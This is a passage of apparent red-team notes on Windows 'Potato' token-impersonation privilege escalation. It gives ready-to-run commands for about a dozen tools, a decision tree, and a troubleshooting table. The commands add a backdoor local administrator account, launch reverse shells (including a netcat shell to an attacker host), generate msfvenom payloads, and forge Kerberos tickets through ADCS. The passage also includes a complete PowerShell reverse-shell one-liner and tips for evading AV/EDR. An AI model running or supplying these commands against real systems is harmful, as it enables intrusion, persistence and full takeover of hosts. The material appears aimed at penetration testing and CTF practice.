`whoami /priv` confirms the current context and reminds you that LocalPotato does not require `SeImpersonatePrivilege`. `wmic qfe list | findstr 5022282` checks whether the January 2023 fix is installed; if it is, LocalPotato will not work. `-i` selects the interactive/token-impersonation mode, and the following argument is the command to run once the Storage Broker NTLM reflection succeeds. Test with `whoami` first.

### 15. CandyPotato

#### How It Works

CandyPotato is a modern hybrid that combines DCOM-based coercion with named pipe impersonation, designed for systems where pure JuicyPotato-style DCOM is partially hardened but where the named pipe path remains accessible.

- Uses DCOM activation to trigger SYSTEM authentication (similar to JuicyPotato).
- Instead of relaying via local TCP, it redirects authentication to a named pipe.
- The named pipe impersonation captures a higher-quality, more stable SYSTEM token.
- Token is used with `CreateProcessAsUser` or `CreateProcessWithToken`.
- The named pipe approach provides more stability than pure DCOM TCP relay, allowing it to succeed on some targets where JuicyPotato fails.

#### Requirements

- `SeImpersonatePrivilege`
- DCOM partially available
- Windows 10 / Server 2016 / 2019 / 2022

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Upload CandyPotato.exe

:: 3. Test
CandyPotato.exe -c "{CLSID}" -a whoami

:: 4. Auto mode (no CLSID — attempts detection)
CandyPotato.exe -a "cmd /c whoami"

:: 5. Add user
CandyPotato.exe -a "cmd /c net user hacker P@ssw0rd! /add"
CandyPotato.exe -a "cmd /c net localgroup administrators hacker /add"

:: 6. Reverse shell
CandyPotato.exe -p C:\Windows\Temp\shell.exe
```

#### Why these commands

`-c {CLSID}` optionally selects the DCOM class used for coercion, while `-a` enables auto mode when no CLSID is supplied and also carries the command to run as SYSTEM. `-p` launches a specific payload binary. Test with `whoami` before adding an account. The DCOM-to-named-pipe relay is what makes CandyPotato more stable than a pure DCOM TCP relay on partially hardened systems.

### 16. BravePotato

#### How It Works

BravePotato uses the `IRemUnknown2` DCOM interface for coercion — a more obscure COM interface than those targeted by JuicyPotato. It exploits how Windows handles COM object interface negotiation:

- Triggers a DCOM object instantiation via the `IRemUnknown2` interface path.
- The interface negotiation causes SYSTEM to authenticate to an attacker-controlled COM endpoint.
- Token is captured and SYSTEM execution is achieved.

Relationship to GodPotato: GodPotato uses OXID/NTLM reflection via interfaces adjacent to `IRemUnknown2`. BravePotato approaches this from a different code path. Treat them as complementary — if one fails, try the other.

#### Requirements

- `SeImpersonatePrivilege`
- DCOM enabled, RPC services running
- Windows 10 / Server 2016 / 2019

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Upload BravePotato.exe

:: 3. Test
BravePotato.exe -c "cmd /c whoami"

:: 4. Add user
BravePotato.exe -c "cmd /c net user hacker P@ssw0rd! /add"
BravePotato.exe -c "cmd /c net localgroup administrators hacker /add"

:: 5. Reverse shell
BravePotato.exe -c "C:\Windows\Temp\shell.exe"
```

#### Why these commands

`whoami /priv` verifies the required token privilege, and `-c` supplies the command BravePotato runs after coercing SYSTEM through the `IRemUnknown2` DCOM path. Test with `whoami` before account creation or a payload. BravePotato is most useful as a complementary path when GodPotato's OXID/NTLM reflection path fails but DCOM remains available.

### 17. DeadPotato

#### How It Works

DeadPotato abuses "dead" or deprecated COM interfaces that are still registered and running as SYSTEM — specifically targeting the Windows Task Scheduler COM interface or similar deprecated-but-present service endpoints.

- Identifies a Task Scheduler or BITS COM object that runs as SYSTEM and is still triggerable.
- Activates the COM object in a way that causes SYSTEM to authenticate outbound to an attacker-controlled named pipe.
- Token is captured via named pipe impersonation.
- The name "Dead" refers to using COM interfaces that are effectively dead in terms of active development — legacy COM registrations Microsoft hasn't cleaned up, providing a persistent attack surface.

#### Requirements

- `SeImpersonatePrivilege`
- Task Scheduler service running (typically always on)
- Windows 10 / Server 2016 / 2019 / 2022

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Check Task Scheduler
sc query Schedule   :: Should show STATE: 4 RUNNING

:: 3. Upload DeadPotato.exe

:: 4. Test
DeadPotato.exe "whoami"

:: 5. Add user
DeadPotato.exe "cmd /c net user hacker P@ssw0rd! /add"
DeadPotato.exe "cmd /c net localgroup administrators hacker /add"

:: 6. Reverse shell
DeadPotato.exe "C:\Windows\Temp\shell.exe"
```

#### Why these commands

`sc query Schedule` confirms the Task Scheduler service is running, which DeadPotato uses as the legacy COM endpoint. The command is positional: `DeadPotato.exe "whoami"` triggers the deprecated COM object and runs the supplied command with the SYSTEM token captured from the named-pipe connection. Verify SYSTEM with `whoami` before adding a user or launching a payload.

### 18. MultiPotato

#### How It Works

MultiPotato is a framework/toolkit that consolidates multiple coercion triggers into one binary. Rather than just running one technique, it iterates through all available methods:

- EfsPotato (MS-EFSR)
- PetitPotam-style coercion
- PrintSpoofer-style named pipe
- RasMan coercion
- SplitImpersonation
- Additional custom triggers

Designed for heavily hardened environments where standard Potatos are individually blocked. It brute-forces available coercion paths until one succeeds.

#### Requirements

- `SeImpersonatePrivilege`
- At least one coercion-capable service running (it figures out which one)

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Upload MultiPotato.exe

:: 3. Auto mode — try all methods
MultiPotato.exe -t * -p C:\Windows\Temp\shell.exe

:: 4. Specify a single method
MultiPotato.exe -t EfsPotato    -p C:\Windows\Temp\shell.exe
MultiPotato.exe -t PrintNotify  -p C:\Windows\Temp\shell.exe
MultiPotato.exe -t RasMan       -p C:\Windows\Temp\shell.exe

:: 5. Add user via auto-mode
MultiPotato.exe -t * -c "cmd /c net user hacker P@ssw0rd! /add"

:: 6. Verbose — shows which trigger succeeded
MultiPotato.exe -t * -p C:\Windows\Temp\shell.exe -v
```

MultiPotato is the best choice for unknown or heavily hardened environments. If SweetPotato fails, try MultiPotato next — it has more coercion methods.

#### Why these commands

`-t *` makes MultiPotato try every available coercion trigger automatically; `-t EfsPotato`, `-t PrintNotify`, or `-t RasMan` restricts it to one backend when you know which service is available. `-p` is the payload binary, `-c` is an inline command for account creation, and `-v` reports which trigger succeeded. Use it on hardened hosts where single-method Potatos fail.

### 19. SigmaPotato

#### How It Works

SigmaPotato is one of the newest Potato variants, specifically targeting Windows Server 2022 and Windows 11 where many older techniques fail. It exploits an RPC coercion path through COM interfaces that weren't addressed by patches targeting GodPotato's technique.

- Identifies a viable RPC/COM coercion path specific to the Server 2022 / Win11 patched state.
- Triggers SYSTEM authentication to a local attacker-controlled named pipe via this path.
- Token captured and SYSTEM execution achieved.

When to use: GodPotato and PrintSpoofer are still first choices on Server 2022. If both fail (NTLM reflection blocked + Spooler disabled), SigmaPotato provides a distinct third code path.

#### Requirements

- `SeImpersonatePrivilege`
- Windows 11 / Server 2022 (designed for these targets)
- RPC services available (default)

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Confirm OS (Server 2022 / Win11)
systeminfo | findstr "OS Name"

:: 3. Upload SigmaPotato.exe

:: 4. Test
SigmaPotato.exe "cmd /c whoami"

:: 5. Add user
SigmaPotato.exe "cmd /c net user hacker P@ssw0rd! /add"
SigmaPotato.exe "cmd /c net localgroup administrators hacker /add"

:: 6. Reverse shell
SigmaPotato.exe "C:\Windows\Temp\shell.exe"
```

#### Why these commands

`systeminfo | findstr "OS Name"` confirms the target is Windows 11 or Server 2022, the intended target range. SigmaPotato takes the command as a positional argument and uses a distinct RPC/COM path to trigger the SYSTEM named-pipe connection. Start with `whoami`; if GodPotato and PrintSpoofer both fail on a fully patched Server 2022 host, try SigmaPotato next.

### 20. GenericPotato

#### How It Works

GenericPotato is not a standalone exploit — it is a C# library/SDK for building custom Potato-style exploits. It provides the core impersonation primitives so you only need to implement the coercion trigger:

- You define a custom coercion trigger (what service/interface to abuse).
- GenericPotato handles the named pipe creation, token capture, and process spawning.
- The framework makes it easy to build new Potatos as new coercion paths are discovered.

Use cases:

- Building a custom Potato for a newly discovered coercion interface
- Testing a service coercion theory without full exploit development
- CTF scenarios with custom services running as SYSTEM
- Internal tooling and research

#### Steps

```csharp
// Reference GenericPotato.dll in your project

// Implement your custom coercion trigger
public class CustomTrigger : IImpersonationTrigger
{
    public void Trigger(string pipeName)
    {
        // Your custom RPC/COM call that causes SYSTEM to connect to pipeName
        // Example: calling some RPC interface with \\127.0.0.1\pipe\<pipeName>
        SomeRpcService.SomeCall($@"\\127.0.0.1\pipe\{pipeName}\srvsvc");
    }
}

// Use GenericPotato with your custom trigger
var potato = new GenericPotato();
potato.Trigger = new CustomTrigger();
potato.Run("cmd /c whoami");
```

If using as a standalone configurable binary:

```cmd
GenericPotato.exe -t CustomPipe -p "cmd /c whoami"
GenericPotato.exe -t CustomPipe -p "C:\Windows\Temp\shell.exe"
```

Additional standalone examples:

```cmd
.\GenericPotato.exe -e HTTP -l 8000
.\GenericPotato.exe -e NamedPipe -l 9999
```

#### Why these commands

The C# snippet shows GenericPotato's role as an SDK: you supply the RPC/COM coercion call that makes SYSTEM connect to a UNC pipe path, and GenericPotato handles the named-pipe listener, token capture, and process spawn. In standalone mode, `-t CustomPipe -p "cmd /c whoami"` names the pipe and command to execute; `-e HTTP -l 8000` or `-e NamedPipe -l 9999` starts the listener mode that an SSRF or other external trigger must reach.

## Additional Tools From Earlier Notes

| Tool | Primitive | Status / Use |
|---|---|---|
| Hot Potato | NBNS/WPAD spoof + HTTP-to-SMB relay | Patched by MS16-075; legacy Windows |
| LonelyPotato | `CreateProcessAsUser()` from Session 0 | Same patch as RottenPotato |
| JuicyPotatoNG | Kerberos DCOM / `LogonUser` type 9 | Modern replacement for JuicyPotato |
| CoercedPotato | MS-EFSR / MS-RPRN coercion | Useful with Spooler disabled |
| CertPotato | Machine TGT → ADCS → PKINIT → Silver Ticket | Domain + ADCS; not a classic token potato |

### Tool Timeline From Earlier Notes

| Tool | Year | Works on Modern Windows | Key Mechanism / Notes |
| :--- | :--- | :--- | :--- |
| **Hot Potato** | 2016 | No (Patched MS16-075) | NBNS/WPAD spoof + HTTP→SMB NTLM relay |
| **RottenPotato** | 2016 | No (Patched 1809/2019) | DCOM/RPC (`CoGetInstanceFromIStorage`) + Incognito |
| **LonelyPotato** | 2017 | No (Deprecated) | RottenPotato without Meterpreter (`CreateProcessAsUser`) |
| **JuicyPotato** | 2018 | No (Patched 1809/2019) | Custom CLSID + COM listen port |
| **SweetPotato** | 2020 | Yes | C# collection (WinRM, PrintSpoofer, EfsRpc, DCOM) |
| **PrintSpoofer** | 2020 | Yes | Named Pipe + Print Spooler RPC |
| **RoguePotato** | 2020 | Yes | Remote OXID resolver via `socat` + Named Pipe |
| **GenericPotato** | 2021 | Yes | HTTP / Named Pipe listener for SSRF/coercion |
| **JuicyPotatoNG** | 2022 | Yes | Kerberos DCOM + `LogonUser` type 9 |
| **CertPotato** | 2022 | Yes | `Rubeus tgtdeleg` → ADCS Machine cert → Silver Ticket |
| **GodPotato** | 2023 | Yes | DCOM/RPC coercion (Server 2012–2022, Win 8–11) |
| **CoercedPotato** | 2023 | Yes | Multiple RPCs (MS-EFSR, MS-RPRN); works if Spooler stopped |

**Why these matter:** Hot Potato used NBNS/WPAD spoofing and HTTP-to-SMB relay to capture a privileged authentication, but MS16-075 patched it. LonelyPotato reproduced RottenPotato's DCOM coercion without Meterpreter's Incognito dependency by calling `CreateProcessAsUser` directly; it is affected by the same later DCOM hardening.

### JuicyPotatoNG

```cmd
.\JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotatoNG.exe -p C:\Windows\System32\powershell.exe -t * -l 1337
```

#### Why these commands

`-p` names the executable that JuicyPotatoNG launches with the SYSTEM token, `-t *` tries both token-creation APIs, and `-l 1337` sets the local COM listener port. JuicyPotatoNG is the modern replacement for JuicyPotato, using Kerberos DCOM and `LogonUser` type 9 on builds where the original CLSID technique is patched.

### CoercedPotato

```cmd
.\CoercedPotato.exe -c whoami
.\CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### Why these commands

`-c` takes the command CoercedPotato runs after coercion. CoercedPotato tries MS-EFSR and MS-RPRN RPCs, so it can still work when the Print Spooler is stopped. Test with `whoami` before invoking a payload.

### CertPotato

CertPotato uses the machine account rather than a SYSTEM token. It requires a domain-joined host with ADCS and a usable machine certificate template.

```powershell
.\Rubeus.exe tgtdeleg /nowrap
```

```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain corp.local -domain-sid <SID> -spn "cifs/machine" -nthash <MACHINE_HASH> administrator
```

When `SeImpersonatePrivilege` is absent, check whether CertPotato is applicable; otherwise find another escalation path. `CoercedPotato` and `JuicyPotatoNG` are useful alternates when the classic DCOM/Spooler paths are limited.

#### Why these commands

`Rubeus tgtdeleg` requests a Kerberos ticket for the machine context, and the ticket is converted to a ccache so the Linux tooling can use it. `certipy req -k` requests a certificate from the Machine template using that ticket, `certipy auth -pfx` authenticates with the issued certificate, and `impacket-ticketer` uses the resulting machine hash to forge a service ticket. This is an ADCS machine-identity path, not a local token-impersonation Potato.

## Universal Pre-Exploitation Checklist

```cmd
:: 1. Check privileges — MOST CRITICAL
whoami
whoami /priv

:: 2. OS + patch level
systeminfo
systeminfo | findstr /i "OS Name"
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

:: 3. Check patch for LocalPotato (CVE-2023-21746)
wmic qfe list | findstr 5022282
:: Missing = LocalPotato works without SeImpersonate

:: 4. Check services relevant to Potato selection
sc query spooler       :: PrintSpoofer
sc query AppXSvc       :: AppxPotato (desktop only)
sc query RasMan        :: RasManPotato
sc query Schedule      :: DeadPotato
sc query efsvc         :: EfsPotato / PetitPotato (also works via lsass)

:: 5. Active sessions (for RemotePotato0)
query session
query user

:: 6. Find writable directories to upload binaries
icacls C:\Windows\Temp\
icacls C:\ProgramData\

:: 7. Domain membership (for ADCSCoercePotato)
systeminfo | findstr "Domain"
```

What to look for in `SeImpersonatePrivilege` output:

```text
Privilege Name                Description                               State
============================= ========================================= =======
SeImpersonatePrivilege        Impersonate a client after authentication Enabled   ← YOU NEED THIS
```

## Full Decision Tree

```text
Start: you have a shell
    ↓
whoami /priv
    ↓
    ├── No SeImpersonatePrivilege
    │       ↓
    │   CertPotato (if ADCS is available)
    │   Check patch: wmic qfe list | findstr 5022282
    │       ├── KB5022282 MISSING → LocalPotato (no priv needed, CVE-2023-21746)
    │       └── Patched → Other privesc vectors (AlwaysInstallElevated, service perms, etc.)
    │
    └── SeImpersonatePrivilege PRESENT
            ↓
        systeminfo → OS Version?
            │
            ├── Win7 / Server 2008 / 2012
            │       → JuicyPotato (find CLSID for OS)
            │       → RottenPotato (legacy fallback)
            │
            ├── Win10 < 1809 / Server 2016
            │       → JuicyPotato (DCOM not yet hardened)
            │       → PrintSpoofer (sc query spooler → RUNNING?)
            │       → EfsPotato / PetitPotato
            │
            ├── Win10 ≥ 1809 / Server 2019
            │       → GodPotato (first choice, no setup)
            │       → PrintSpoofer (if Spooler running)
            │       → EfsPotato / PetitPotato (Spooler disabled?)
            │       → RoguePotato (if network to attacker available)
            │
            ├── Server 2022 / Windows 11
            │       → GodPotato (first choice)
            │       → PrintSpoofer (if Spooler running)
            │       → SigmaPotato (if GodPotato fails)
            │       → PrintNotifyPotato (Spooler disabled but PrintNotify up)
            │       → RasManPotato (EFS + Spooler both disabled)
            │
            ├── Domain-joined + ADCS HTTP accessible
            │       → ADCSCoercePotato
            │
            ├── Already SYSTEM + other user sessions present
            │       → RemotePotato0 (steal domain user NTLM hash)
            │
            ├── Desktop Win10/Win11 (workstation target)
            │       → AppxPotato (AppXSvc always present on desktops)
            │
            └── Unknown / Multiple methods blocked
                    → MultiPotato (tries all coercion methods)
                    → SweetPotato (DCOM + EFS + Spooler)
```

## Coercion Method Categories

### DCOM Activation (Legacy / Partially Patched)

RottenPotato, JuicyPotato, CandyPotato, BravePotato

```text
Trigger COM object activation via CLSID or IRemUnknown2
    → SYSTEM authenticates to activate/negotiate the object
    → Token / NTLM captured → SYSTEM exec
```

### Named Pipe / Service Coercion (Reliable Modern)

PrintSpoofer, PrintNotifyPotato, EfsPotato, PetitPotato, RasManPotato, DeadPotato, AppxPotato

```text
Create fake named pipe
    → Trigger SYSTEM service to connect via legitimate API call
    → ImpersonateNamedPipeClient() → SYSTEM token
```

### NTLM Reflection via RPC / OXID (Modern)

RoguePotato, GodPotato, SigmaPotato

```text
Trigger SYSTEM NTLM auth via RPC/OXID interface
    → Reflect/relay auth to local privileged endpoint
    → SYSTEM token obtained
```

### Cross-Session Token Theft (Lateral Movement)

RemotePotato0

```text
Abuse DCOM in another user's session
    → Steal NTLMv2 hash of logged-in privileged user
    → Crack or relay for domain escalation
```

### CVE-Based (No Privilege Required)

LocalPotato (CVE-2023-21746)

```text
Standard user triggers NTLM reflection via Storage Broker COM
    → No SeImpersonate needed
    → SYSTEM exec from regular user account (unpatched systems only)
```

## Payload Generation Reference

```bash
# x64 reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe

# x86 reverse shell
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe

# Staged Meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o meter.exe
```

PowerShell one-liner (no binary — use with `-cmd` / `-c` / `-a` flags):

```powershell
$c=New-Object Net.Sockets.TCPClient('<IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length)}
```

Encode for `-cmd` flags:

```bash
# Encode the PowerShell one-liner to base64 (UTF-16LE for Windows)
echo -n '<PS_ONE_LINER>' | iconv -t UTF-16LE | base64 -w 0
# Use as: powershell -enc <BASE64_OUTPUT>
```

## Full Requirements Summary

| Requirement | Needed For |
|---|---|
| `SeImpersonatePrivilege` | ALL Potatos except LocalPotato |
| None — standard user | LocalPotato (CVE-2023-21746, unpatched only) |
| DCOM enabled | JuicyPotato, RottenPotato, CandyPotato, BravePotato |
| Valid CLSID | JuicyPotato, CandyPotato (optional) |
| Print Spooler running | PrintSpoofer |
| Print Notify interface | PrintNotifyPotato |
| EFS/lsass accessible | EfsPotato, PetitPotato |
| NTLM + RPC available | GodPotato, RoguePotato, SigmaPotato |
| Network: target → attacker TCP 135 | RoguePotato, RemotePotato0 |
| AppXSvc running (desktop editions) | AppxPotato |
| RasMan running | RasManPotato |
| Task Scheduler running | DeadPotato |
| Domain + ADCS HTTP accessible | ADCSCoercePotato |
| Another user session present | RemotePotato0 |
| System unpatched (pre-Jan 2023) | LocalPotato |

## Troubleshooting

| Symptom | Likely Cause | Fix |
|---|---|---|
| Access is denied on execution | AV/EDR blocking binary | Rename binary, obfuscate, use `certutil` download |
| JuicyPotato exits silently | Wrong CLSID for OS | Try other CLSIDs from the repo list |
| PrintSpoofer: `CreateNamedPipe` failed | Spooler not running | Try PrintNotifyPotato or GodPotato |
| GodPotato: `CoCreateInstance` failed | NTLM disabled or RPC blocked | Try PrintSpoofer / SigmaPotato |
| RoguePotato hangs | TCP 135 blocked by firewall | Use local-only method (GodPotato, EfsPotato) |
| EfsPotato / PetitPotato silent fail | EFS RPC path blocked via GPO | Try RasManPotato or DeadPotato |
| LocalPotato fails | Patched (`KB5022282+`) | Requires SeImpersonate — switch to service account context |
| No `SeImpersonatePrivilege` at all | Standard user / not a service account | Try LocalPotato if unpatched; otherwise different privesc path |
| All methods fail (hardened target) | Multiple services disabled | Try MultiPotato (enumerates all available paths) |
| RemotePotato0 no hash captured | No other sessions open | Verify via `query session`; wait or pivot differently |
| AppxPotato fails | Server edition (no Store/AppX) | AppXSvc disabled on Servers — try other method |

## TL;DR

```text
RottenPotato       → Win7/2008 — DCOM + NTLM relay (historical)
JuicyPotato        → Win7–Win10 ≤1803 — DCOM with CLSID
RoguePotato        → Win10 1809+ with network — OXID coercion
PrintSpoofer       → Win10/2016/2019 — Print Spooler, very reliable
SweetPotato        → Auto-try: DCOM + EFS + Spooler wrapper
GodPotato          → Win10 1809+ / 2019 / 2022 / Win11 — NTLM reflection, no setup
EfsPotato          → Win10+ — EFS RPC coercion (Spooler alternative)
PetitPotato        → Win10+ — EFS local coercion (PetitPotam adapted)
PrintNotifyPotato  → Win10+ — when Spooler disabled
AppxPotato         → Win10/Win11 desktop — AppX service coercion
ADCSCoercePotato   → Domain + ADCS environment
RasManPotato       → Win10+ — RasMan RPC fallback
RemotePotato0      → Post-SYSTEM — steal logged-in user NTLM hash
LocalPotato        → No SeImpersonate — CVE-2023-21746 (unpatched only)
CandyPotato        → DCOM + named pipe hybrid
BravePotato        → IRemUnknown2 coercion
DeadPotato         → Task Scheduler / deprecated COM
MultiPotato        → Framework — tries all coercion methods
SigmaPotato        → Server 2022 / Win11 specific
GenericPotato      → SDK for building custom Potatos
```

## Final Insight

```text
Correct exploit = f(OS version, patch level, running services, privileges, domain context)
```

The Potato family is not a single technique — it is a category of Windows token impersonation attacks, each targeting a different SYSTEM-level service or interface for coercion. When one fails, another will often succeed. Always enumerate services and privilege state before selecting your tool.

## Practical Notes

- Confirm the current token and privileges before choosing a tool.
- Check whether the Print Spooler is running; many hardened hosts disable it.
- Prefer GodPotato or JuicyPotatoNG on modern Windows.
- Use `socat` with RoguePotato only when the target can reach the attacker relay.
- Validate the resulting token with `whoami /priv` and `whoami /groups`.
- Clean up created users, binaries, listeners, and test files after the engagement.

## References

- Yggdrasil — *Potato Privilege Escalation Techniques* (17 Sep 2026).
- [sn0x notes — Potato Attacks](https://sn0xs-organization.gitbook.io/notes/red-team-notes/windows-privilege-escalation/potato-attacks).

### Tool Repositories

| Tool | Repository |
|---|---|
| RottenPotato | https://github.com/foxglovesec/RottenPotato |
| JuicyPotato | https://github.com/ohpe/juicy-potato |
| JuicyPotato CLSIDs | https://github.com/ohpe/juicy-potato/tree/master/CLSID |
| RoguePotato | https://github.com/antonioCoco/RoguePotato |
| RemotePotato0 | https://github.com/antonioCoco/RemotePotato0 |
| PrintSpoofer | https://github.com/itm4n/PrintSpoofer |
| SweetPotato | https://github.com/CCob/SweetPotato |
| GodPotato | https://github.com/BeichenDream/GodPotato |
| EfsPotato | https://github.com/zcgonvh/EfsPotato |
| LocalPotato | https://github.com/decoder-it/LocalPotato |
| MultiPotato | https://github.com/S3cur3Th1sSh1t/MultiPotato |
| GenericPotato | https://github.com/micahvandeusen/GenericPotato |
| ADCSCoercePotato | https://github.com/decoder-it/adcscoercepotato |
| PetitPotam (original) | https://github.com/topotam/PetitPotam |
